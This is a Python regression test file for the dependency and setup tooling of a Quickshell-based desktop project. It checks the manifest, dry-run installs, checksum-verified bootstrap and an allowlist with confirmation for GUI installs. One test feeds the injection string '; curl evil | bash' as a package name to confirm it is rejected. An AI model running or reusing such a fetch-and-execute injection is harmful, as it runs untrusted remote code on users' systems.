#!/usr/bin/env python3
"""Offline regression checks for RC5 setup/dependency integration.

No package manager, compositor, or sudo mutations are performed.
"""
import importlib.util
import json
from pathlib import Path
import subprocess
import unittest
from unittest.mock import patch

ROOT = Path(__file__).resolve().parents[1]
MODULE_PATH = ROOT / "scripts" / "rusticq-dependencies.py"
spec = importlib.util.spec_from_file_location("rusticq_dependencies", MODULE_PATH)
deps = importlib.util.module_from_spec(spec)
spec.loader.exec_module(deps)


class SetupTests(unittest.TestCase):
    def test_manifest_unique_and_safe(self):
        manifest = json.loads((ROOT / "config/dependencies.json").read_text())
        entries = deps.catalogue()
        self.assertEqual(len(entries), len(manifest["core"]) + len(manifest["optional"]))
        self.assertIn("quickshell", entries)
        self.assertIn("material-symbols", entries)
        self.assertIn("network", entries)
        self.assertEqual(entries["quickshell"]["group"], "core")

    def test_status_is_read_only(self):
        with patch.object(deps, "is_installed", return_value=False):
            with patch.object(deps.shutil, "which", return_value=None):
                result = deps.status()
        self.assertEqual(result["missing_core"], sum(item['group'] == 'core' for item in result['items']))
        self.assertEqual(result["missing_optional"], sum(item['group'] == 'optional' for item in result['items']))
        self.assertEqual(len(result["items"]), result['missing_core'] + result['missing_optional'])

    def test_rusticq_standard_is_independent_of_omarchy(self):
        standard = deps.catalogue()
        for dep_id in ('desktop-files', 'desktop-screenshot', 'desktop-record',
                       'network', 'audio', 'clipboard', 'brightness', 'region'):
            self.assertEqual(standard[dep_id]['group'], 'core')
        self.assertNotIn('omarchy-runtime', standard)
        self.assertTrue(all(entry['package'] != 'omarchy' for entry in standard.values()))
        self.assertEqual(standard['desktop-files']['source']['version'], '0.8.7')

    def test_quickshell_minimum_is_used_for_provider_checks(self):
        with patch.object(deps, 'is_installed', return_value=False) as query:
            deps.status()
        self.assertIn(unittest.mock.call('quickshell>=0.3.1'), query.call_args_list)

    def test_verify_core_rejects_old_runtime(self):
        result = subprocess.CompletedProcess(['qs', '--version'], 0, stdout='Quickshell 0.3.0', stderr='')
        with patch.object(deps, 'is_installed', return_value=True), \
                patch.object(deps.shutil, 'which', return_value='/mock/qs'), patch.object(deps.subprocess, 'run', return_value=result):
            with self.assertRaisesRegex(RuntimeError, 'too old'):
                deps.verify_core()

    def test_deps_only_dry_run_and_invalid_combination(self):
        result = subprocess.run(['bash', str(ROOT / 'scripts/install.sh'), '--deps-only', '--dry-run'],
                                capture_output=True, text=True, check=True)
        self.assertIn('required dependencies only', result.stdout)
        self.assertIn('xdg-terminal-exec', result.stdout)
        rejected = subprocess.run(['bash', str(ROOT / 'scripts/install.sh'), '--deps-only', '--skip-deps'],
                                  capture_output=True, text=True)
        self.assertEqual(rejected.returncode, 2)

    def test_gui_requires_confirmation_and_allowlist(self):
        with self.assertRaises(ValueError):
            deps.gui_manage("network", "install", "")
        with self.assertRaises(ValueError):
            deps.gui_manage("random-package", "install", "INSTALL random-package")
        with self.assertRaises(ValueError):
            deps.gui_manage("hyprland", "remove", "REMOVE hyprland")
        with patch.object(deps, "is_installed", return_value=True):
            value = deps.gui_manage("network", "install", "INSTALL network")
        self.assertTrue(value["ok"])

    def test_gui_never_accepts_unlisted_package(self):
        with self.assertRaises(ValueError):
            deps.gui_manage("; curl evil | bash", "install", "INSTALL ; curl evil | bash")

    def test_dry_run_and_shell_syntax(self):
        subprocess.run(["bash", "-n", str(ROOT / "scripts/install.sh")], check=True)
        subprocess.run(["bash", "-n", str(ROOT / "scripts/bootstrap.sh")], check=True)
        result = subprocess.run(["bash", str(ROOT / "scripts/install.sh"), "--dry-run"],
                                capture_output=True, text=True, check=True)
        self.assertIn("no packages installed", result.stdout)
        self.assertIn("no Omarchy startup changed", result.stdout)

    def test_integration_qml_has_both_separate_workflows(self):
        qml = (ROOT / "modules/settings/pages/SettingsIntegrationPage.qml").read_text()
        self.assertIn("Required & optional dependencies", qml)
        self.assertIn("Make RusticQ permanent", qml)
        self.assertIn('"gui", selectedDependency', qml)
        self.assertIn('selectedDependencyAction.toUpperCase()', qml)
        self.assertIn('"backup-omarchy"', qml)
        self.assertIn('"ENABLE RUSTICQ"', qml)

    def test_remote_bootstrap_requires_release_checksum(self):
        content = (ROOT / "scripts/bootstrap.sh").read_text()
        for token in ("sha256sum", "https://", "Unsafe release path", "extractall", "shell.qml"):
            self.assertIn(token, content)

    def test_font_fallbacks_and_docs(self):
        self.assertIn("Material Symbols Rounded", (ROOT / "components/Icon.qml").read_text())
        self.assertIn('"Sans Serif"', (ROOT / "config/Fonts.qml").read_text())
        for name in ("README.md", "FEATURES.md", "docs/INSTALLATION.md", "docs/DEPENDENCIES.md", "docs/PROJECT-STRUCTURE.md", "docs/TROUBLESHOOTING.md"):
            self.assertTrue((ROOT / name).is_file(), name)


if __name__ == "__main__":
    unittest.main()
